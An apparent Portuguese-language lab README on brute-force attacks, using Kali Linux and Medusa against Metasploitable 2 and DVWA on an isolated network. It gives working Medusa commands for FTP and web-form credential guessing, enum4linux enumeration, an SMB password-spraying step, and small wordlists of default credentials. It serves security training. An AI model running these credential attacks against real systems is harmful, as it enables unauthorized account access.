# Laboratório de Ataques de Força Bruta — Kali Linux + Medusa

Simulação de ataques de força bruta em FTP, formulário web (DVWA) e SMB (password spraying), usando Kali Linux + Medusa contra Metasploitable 2, em ambiente de rede isolada.

## Ambiente

- Kali Linux (atacante) e Metasploitable 2 (alvo) em VirtualBox, rede interna (host-only).
- DVWA rodando dentro do Metasploitable 2.

## Cenário 1 — Força bruta em FTP

```bash
medusa -h 192.168.56.103 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp
```
## Cenário 2 — Formulário web (DVWA)

```bash
medusa -h 192.168.56.103 -U wordlists/users.txt -P wordlists/passwords.txt -M http \
  -m DIR:/dvwa/vulnerabilities/brute/ \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY_SIGNAL:"Username and/or password incorrect" \
  -T 4
```
## Cenário 3 — Password spraying em SMB

Enumeração de usuários:
```bash
enum4linux -a 192.168.56.103
```

Spraying:
```bash
chmod +x scripts/smb_spray.sh
./scripts/smb_spray.sh 192.168.56.103 wordlists/users_enumerados.txt
```
## Arquivos importantes
[users.txt](https://github.com/user-attachments/files/36063396/users.txt)
msfadmin
admin
user
root
service
[passwords.txt](https://github.com/user-attachments/files/36063408/passwords.txt)
msfadmin
123456
password
admin
toor
